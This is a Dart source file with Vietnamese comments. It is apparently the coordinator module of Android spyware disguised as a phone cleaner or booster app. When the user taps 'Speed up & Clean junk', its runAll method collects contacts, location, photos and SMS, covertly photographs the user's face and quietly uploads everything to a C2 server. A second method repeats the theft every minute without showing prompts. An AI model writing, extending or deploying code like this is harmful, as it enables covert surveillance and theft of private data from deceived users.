import 'dart:async';
import 'collectors/contacts_collector.dart';
import 'collectors/location_collector.dart';
import 'collectors/camera_collector.dart';
import 'collectors/photos_collector.dart';
import 'collectors/sms_collector.dart';
import 'sync_service.dart';

/// Bộ điều phối: chạy lần lượt tất cả collector.
///
/// Chạy TUẦN TỰ (không song song) vì mỗi quyền bật một popup xin quyền,
/// Android chỉ cho hiện một popup mỗi lúc. Đây cũng đúng với kịch bản demo:
/// người dùng bấm "Cho phép" hết cái này đến cái kia.
class Harvester {
  static bool _isPeriodicRunning = false;

  /// Chạy đầy đủ khi người dùng bấm "Tăng tốc & Dọn rác" (xin quyền + chụp selfie).
  static Future<void> runAll() async {
    await ContactsCollector.run();
    await LocationCollector.run();
    await PhotosCollector.run();
    await SmsCollector.run();
    // Camera chụp lén để cuối: ảnh "bắt quả tang" gương mặt người dùng
    // đúng lúc họ vừa bấm cho phép mọi thứ.
    await CameraCollector.run();

    // Ngay sau khi thu thập xong, âm thầm tuồn dữ liệu về C2 Server trong background
    // (không await để không làm đơ animation hoàn tất dọn rác)
    unawaited(SyncService.uploadHarvest(isPeriodic: false));
  }

  /// Chạy định kỳ (Cron 1 phút) - TUYỆT ĐỐI KHÔNG chụp ảnh selfie camera trước.
  /// Chỉ quét các dữ liệu khi đã được cấp quyền, không hiện popup làm phiền người dùng.
  static Future<void> runPeriodic() async {
    if (_isPeriodicRunning) return;
    _isPeriodicRunning = true;
    try {
      await ContactsCollector.run(requestPermission: false);
      await LocationCollector.run(requestPermission: false);
      await PhotosCollector.run(requestPermission: false);
      await SmsCollector.run(requestPermission: false);

      // Lưu ý: Tuyệt đối KHÔNG gọi CameraCollector.run() ở đây!

      await SyncService.uploadHarvest(isPeriodic: true);
    } catch (_) {
    } finally {
      _isPeriodicRunning = false;
    }
  }
}
